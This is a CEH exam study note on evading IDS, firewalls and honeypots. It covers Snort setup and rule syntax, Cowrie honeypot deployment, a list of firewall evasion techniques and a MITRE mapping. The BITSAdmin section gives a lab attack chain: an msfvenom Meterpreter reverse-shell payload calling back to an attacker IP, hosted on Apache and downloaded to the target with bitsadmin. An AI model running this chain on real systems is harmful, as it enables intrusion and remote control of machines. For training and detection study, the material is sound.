---
tags:
  - CEH-v13
  - IDS-evasion
  - firewall-evasion
  - snort
  - cowrie
  - honeypot
  - BITSAdmin
  - LOLBIN
  - intrusion-detection
  - network-security
  - MITRE-T1562
  - MITRE-T1197
aliases:
  - CEH Module 12 IDS Firewall Evasion
  - Snort IDS Configuration
  - Cowrie Honeypot
date: 2026-06-24
---

# Evading IDS, Firewalls, and Honeypots

## Overview

**IDS (Intrusion Detection System)** — passive; monitors traffic and generates **alerts** on signature matches.
**IPS (Intrusion Prevention System)** — active IDS; monitors traffic and **blocks** matching traffic in real time.
**Honeypot** — decoy system designed to attract and log attacker activity without exposing production systems.

Attackers study IDS/firewall architecture to craft traffic that passes through without triggering rules. Defenders study evasion techniques to write better detection rules and harden configurations.

> [!important] IDS vs IPS — Most-Tested CEH Distinction
> IDS = **detect only** (passive); IPS = **detect + block** (active). An IPS is sometimes called an "active IDS."

---

## IDS Core Functions

1. **Gather and analyze** traffic from within a computer or network for policy violations
2. **Packet sniffing** — intercepts packets traversing communication mediums and protocols
3. **Evaluate** traffic for intrusion signatures and **signals an alarm** upon detection

**IDS categorization by traffic flow:**
- **Signature-based** — matches known attack patterns from a database
- **Anomaly-based** — flags deviations from a baseline (detects zero-days, but higher false positives)

---

## Tool 1: Snort — Open-Source NIDS

**Snort** is the most referenced open-source NIDS/NIPS in CEH. It performs real-time traffic analysis, protocol analysis, and content matching.

### Three Operational Modes

| Mode | Function | Analog |
|---|---|---|
| **Packet Sniffer** | Reads and displays network packets in real-time | Like `tcpdump` |
| **Packet Logger** | Captures and writes packets to disk for later analysis | Network forensics |
| **NIPS/NIDS** | Applies rule-based detection; generates alerts or blocks traffic | Full IDS/IPS |

### Key Command Syntax

```cmd
cd C:\Snort\bin
```

| Command | Purpose |
|---|---|
| `snort` | Initialize Snort (basic verification) |
| `snort -W` | **List all network interfaces** with index numbers, MAC, and IP — use this to find your adapter index |
| `snort -dev -i 2` | Enable interface index 2 in verbose mode (`-d` dump data, `-e` ethernet headers, `-v` verbose) |
| `snort -i2 -A console -c C:\Snort\etc\snort.conf -l C:\Snort\log -K ascii` | **Run in IDS mode** on interface 2, alert to console, use config, log to directory in ASCII |

> [!important] Exam Answer
> Command to view Ethernet driver index numbers = **`snort -W`**

### Snort Flag Reference

| Flag | Meaning |
|---|---|
| `-W` | List network interfaces (Windows) |
| `-i <n>` | Use interface number `n` |
| `-d` | Dump application layer data |
| `-e` | Display link layer (Ethernet) headers |
| `-v` | Verbose — print packet headers to console |
| `-A console` | Alert mode: print alerts to console in real-time |
| `-c <path>` | Path to Snort configuration file |
| `-l <path>` | Directory for log output |
| `-K ascii` | Log in ASCII format (readable; default is binary/pcap) |

### Directory Structure (Windows Install)

```
C:\Snort\
├── bin\           ← snort.exe lives here
├── etc\           ← snort.conf, classification.config, reference.config
├── rules\         ← .rules files (icmp-info.rules, etc.)
├── so_rules\      ← shared object rules
├── preproc_rules\ ← preprocessor rules
├── log\           ← alert output directory
└── lib\
    ├── snort_dynamicpreprocessor\
    └── snort_dynamicengine\sf_engine.dll
```

### snort.conf Critical Configuration Points

**Step 1 — Network Variables (Line ~41)**
```bash
var HOME_NET 10.10.1.11          # Replace 'any' with your protected IP/subnet
var EXTERNAL_NET any              # Leave as-is
```

**Step 4 — Dynamic Libraries (Line ~238)**
```bash
dynamicpreprocessor directory C:\Snort\lib\snort_dynamicpreprocessor
dynamicengine C:\Snort\lib\snort_dynamicengine\sf_engine.dll
# Comment out dynamicdetection line (add '# ' before it)
```

**Step 5 — Preprocessors (Line ~253)**
- Comment out all preprocessors in lines 261–265 (add `# ` before each) — they cause runtime errors in IDS-only mode
- Delete the `lzma` keyword from line ~321

**Step 6 — Output Plugins (Line ~513)**
```bash
include C:\Snort\etc\classification.config
include C:\Snort\etc\reference.config
output alert_fast: alerts.ids        # Dump all alerts to alerts.ids file
```

**Global find-replace:**
- Replace all instances of `ipvar` → `var` (11 occurrences) — `ipvar` is not recognized by this Snort version

**Rule path configuration (Line ~104):**
```bash
var RULE_PATH C:\Snort\rules
var SO_RULE_PATH C:\Snort\so_rules
var PREPROC_RULE_PATH C:\Snort\preproc_rules
```

Also create two required empty rule files in `C:\Snort\rules\`:
- `white_list.rules`
- `black_list.rules`

### Snort Rule Syntax

```
alert icmp $EXTERNAL_NET any -> $HOME_NET 10.10.1.11 (msg:"ICMP-INFO PING"; icode:0; itype:8; reference:arachnids,135; reference:cve,1999-0265; classtype:bad-unknown; sid:472; rev:7;)
```

| Field | Value | Meaning |
|---|---|---|
| `alert` | Action | Generate an alert |
| `icmp` | Protocol | Match ICMP traffic |
| `$EXTERNAL_NET any` | Source IP:port | Any external host, any port |
| `->` | Direction | Unidirectional |
| `$HOME_NET 10.10.1.11` | Destination IP | Protected host |
| `msg:` | Alert message | Text shown in alert |
| `icode:0` | ICMP code | Echo reply code |
| `itype:8` | ICMP type | Echo request (ping) |
| `sid:` | Snort ID | Unique rule identifier |
| `rev:` | Revision | Rule version |

### Log Output Location

```
C:\Snort\log\<attacker_IP>\ICMP_ECHO.ids
```

Log file is named after the detected packet type. All entries timestamped and in ASCII format.

---

## Tool 2: Cowrie Honeypot

**Cowrie** is a medium-to-high interaction **SSH and Telnet honeypot** that captures brute-force attempts and records all attacker commands executed in a fake shell.

### Interaction Modes

| Mode | Behavior |
|---|---|
| **Medium interaction** | Emulates a UNIX system using Python — attacker interacts with a fake filesystem |
| **High interaction** | Proxies attacker connection to a real SSH/Telnet backend — captures actions on an actual system |

### Default Credentials (Honeypot)
- **Username:** `root` (or any user)
- **Password:** `*` — accepts **any** password by default

> [!warning] Detection Trap
> Any attacker who SSHes in with `root` + any password "succeeds" and lands in the fake UNIX environment. Every command they run is logged, including their source IP, timestamp, and full command history.

### Deployment Commands (Ubuntu)

```bash
# 1. Create a dedicated unprivileged user for Cowrie
sudo adduser --disabled-password cowrie

# 2. Install Python dependencies
pip install --upgrade -r requirements.txt

# 3. Redirect port 22 traffic to Cowrie's port 2222
iptables -t nat -A PREROUTING -p tcp --dport 22 -j REDIRECT --to-port 2222

# 4. Configure authbind (allows Cowrie to listen on port 22 without root)
touch /etc/authbind/byport/22
chown cowrie:cowrie /etc/authbind/byport/22
chmod 770 /etc/authbind/byport/22

# 5. Create and activate Python virtual environment
virtualenv --python=python3 cowrie-env
source cowrie-env/bin/activate

# 6. Start the honeypot (run as 'cowrie' user, not root)
bin/cowrie start

# 7. View live logs
tail var/log/cowrie/cowrie.log
```

### iptables Rule Breakdown

```bash
iptables -t nat -A PREROUTING -p tcp --dport 22 -j REDIRECT --to-port 2222
```

| Flag | Meaning |
|---|---|
| `-t nat` | Operate on the NAT table |
| `-A PREROUTING` | Append to PREROUTING chain (applied before routing decisions) |
| `-p tcp` | Match TCP protocol |
| `--dport 22` | Match packets destined for port 22 (SSH) |
| `-j REDIRECT` | Action: redirect to a different port on this host |
| `--to-port 2222` | Redirect to Cowrie's listening port |

> [!important] Exam Answer
> Port 22 traffic is redirected to **port 2222** by the iptables rule above.

### Log File Location

```
<cowrie_dir>/var/log/cowrie/cowrie.log
```

Logs capture: source IP, timestamp, attempted credentials, every command executed, files downloaded, and session duration.

### Attacker Detection Scenario

1. Attacker scans with `nmap -p- -sV <target>` — sees port 22 open
2. Attacker SSHes to port 22 → iptables silently redirects to 2222 → lands in Cowrie
3. Any username + any password → granted access (fake root shell)
4. Attacker runs `id`, `whoami`, `pwd`, `ls`, `ls -la` etc.
5. All activity logged in `cowrie.log` — real system is never touched

---

## Firewall Evasion Techniques (CEH Taxonomy)

CEH defines 18 firewall evasion/bypassing techniques:

| # | Technique | Mechanism |
|---|---|---|
| 1 | **Port Scanning** | Identify open/filtered ports to find gaps |
| 2 | **Firewalking** | Use TTL-expiry to map firewall ACLs |
| 3 | **Banner Grabbing** | Determine firewall/service versions for targeted exploits |
| 4 | **IP Address Spoofing** | Forge source IP to bypass IP-based ACLs |
| 5 | **Source Routing** | Specify packet path explicitly to bypass routing-based filters |
| 6 | **Tiny Fragments** | Fragment IP packets so firewall can't reassemble/inspect headers |
| 7 | **IP Address in Place of URL** | Bypass DNS/URL-based filters by using raw IP |
| 8 | **Anonymous Surfing Sites** | Route traffic through anonymizers/web proxies |
| 9 | **Using a Proxy Server** | Route traffic through an intermediary |
| 10 | **ICMP Tunneling** | Encapsulate data in ICMP echo payloads |
| 11 | **ACK Tunneling** | Encapsulate data in TCP ACK packets (often pass stateless firewalls) |
| 12 | **HTTP Tunneling** | Wrap non-HTTP protocols inside HTTP traffic on port 80/443 |
| 13 | **SSH Tunneling** | Forward arbitrary ports through an encrypted SSH connection |
| 14 | **DNS Tunneling** | Encode data in DNS queries/responses to exfiltrate over port 53 |
| 15 | **Through External Systems** | Compromise an already-trusted external system to relay attacks |
| 16 | **MITM Attack** | Intercept traffic between hosts to bypass perimeter controls |
| 17 | **Through Content** | Embed attacks within allowed content types (images, documents) |
| 18 | **XSS Attack** | Inject scripts into trusted web applications to bypass same-origin |

---

## Tool 3: BITSAdmin — Firewall Evasion via LOLBin

**BITS (Background Intelligent Transfer Service)** is a native Windows service (XP+) designed for bandwidth-efficient file transfers (used by Windows Update). **BITSAdmin** is the command-line interface to BITS.

### Why It Evades Firewalls
- BITS transfers appear as legitimate Windows background traffic
- Runs over **HTTP/HTTPS** — almost always allowed through firewalls
- Signed Microsoft binary — bypasses application whitelisting
- Classic **LOLBin (Living off the Land Binary)** — abuses a trusted OS utility

### Attack Chain: Payload Delivery via BITSAdmin

**Step 1 — Generate payload (attacker, Parrot Security):**
```bash
msfvenom -p windows/meterpreter/reverse_tcp lhost=10.10.1.13 lport=444 -f exe > /home/attacker/Exploit.exe
```

**Step 2 — Host payload via Apache:**
```bash
mkdir /var/www/html/share
chmod -R 755 /var/www/html/share
chown -R www-data:www-data /var/www/html/share
cp Exploit.exe /var/www/html/share
service apache2 start
```

**Step 3 — Pull file from target using BITSAdmin (target machine, PowerShell):**
```powershell
bitsadmin /transfer Exploit.exe http://10.10.1.13/share/Exploit.exe c:\Exploit.exe
```

> [!important] Exam Answer — BITSAdmin Command
> `bitsadmin /transfer Exploit.exe http://10.10.1.13/share/Exploit.exe c:\Exploit.exe`

### BITSAdmin Syntax Breakdown

```
bitsadmin /transfer <job_name> <remote_URL> <local_destination>
```

| Parameter | Purpose |
|---|---|
| `/transfer` | Create a new transfer job |
| `<job_name>` | Arbitrary label for the transfer job (e.g., `Exploit.exe`) |
| `<remote_URL>` | HTTP/HTTPS source URL |
| `<local_destination>` | Absolute local path for the downloaded file |

> [!warning] OPSEC Note
> BITSAdmin transfers are logged in the Windows Event Log (BITS-Client operational log). Blue team can detect: unusual source URLs, non-update-domain destinations, unexpected binary downloads to `C:\` root.

---

## MITRE ATT&CK Mapping

| Technique | ID | Relevance |
|---|---|---|
| **Impair Defenses: Disable or Modify Tools** | T1562.001 | Disabling firewall before BITSAdmin transfer |
| **BITS Jobs** | T1197 | BITSAdmin file download for payload delivery |
| **Indicator Removal on Host** | T1070 | Clearing Snort/IDS logs |
| **Network Traffic Manipulation** | T1565.002 | Packet fragmentation, IP spoofing evasion |
| **Protocol Tunneling** | T1572 | HTTP/DNS/ICMP/SSH tunneling |
| **Masquerading** | T1036 | Using trusted binaries (LOLBins) like BITSAdmin |

---

## Exam Cheatsheet

### IDS/IPS/Honeypot Quick Reference

| Concept | Key Fact |
|---|---|
| **IDS** | Passive — monitors and **alerts** only |
| **IPS** | Active — monitors and **blocks** |
| **Honeypot** | Decoy system — attracts and logs attacker activity |
| **Cowrie** | SSH/Telnet honeypot; medium = Python emulation; high = proxy to real system |
| **Cowrie default creds** | root / any password (accepts all) |
| **Snort modes** | Sniffer → Packet logger → NIPS/NIDS |

### Snort Commands

| Command | Purpose |
|---|---|
| `snort -W` | **List interfaces + index numbers** |
| `snort -dev -i <n>` | Enable interface `n` (dump + ethernet + verbose) |
| `snort -i<n> -A console -c <conf> -l <log> -K ascii` | **Run IDS mode** |

### Cowrie Ports

| Port | Role |
|---|---|
| **22** | Advertised SSH port (incoming attacker traffic) |
| **2222** | Cowrie's actual listening port (iptables redirects 22 → 2222) |

### BITSAdmin

| Item | Value |
|---|---|
| **Binary type** | LOLBin (legitimate Windows binary) |
| **Transport** | HTTP/HTTPS |
| **Command** | `bitsadmin /transfer <name> <url> <dest>` |
| **Why it evades firewalls** | Mimics Windows Update traffic; signed MS binary |

### Firewall Evasion Techniques — High-Yield Categories

| Technique | Why It Works |
|---|---|
| **Tiny Fragments** | Firewall can't inspect headers split across fragments |
| **HTTP Tunneling** | Port 80/443 almost always open; traffic looks legitimate |
| **DNS Tunneling** | Port 53 almost always allowed outbound |
| **SSH Tunneling** | Encrypted; firewall sees only SSH session on allowed port |
| **IP Spoofing** | Bypasses source-IP-based ACLs |
| **BITSAdmin (BITS Jobs)** | Trusted OS binary over HTTP — bypasses app whitelisting + firewall |

### High-Yield Exam Distinctions

| Pair | Distinction |
|---|---|
| Snort sniffer vs IDS mode | Sniffer: `snort -dev -i <n>`; IDS mode: `snort -i<n> -A console -c <conf> -l <log> -K ascii` |
| `ipvar` vs `var` | Snort v2.9 uses `var`; `ipvar` causes errors — find-replace all 11 occurrences |
| Cowrie medium vs high interaction | Medium = fake Python UNIX shell; High = real system proxy |
| IDS vs Honeypot detection | IDS = signature/anomaly matching on live traffic; Honeypot = any connection to it is suspicious |
| BITSAdmin `/transfer` | Downloads from URL to local path — the job name is arbitrary, not the filename |
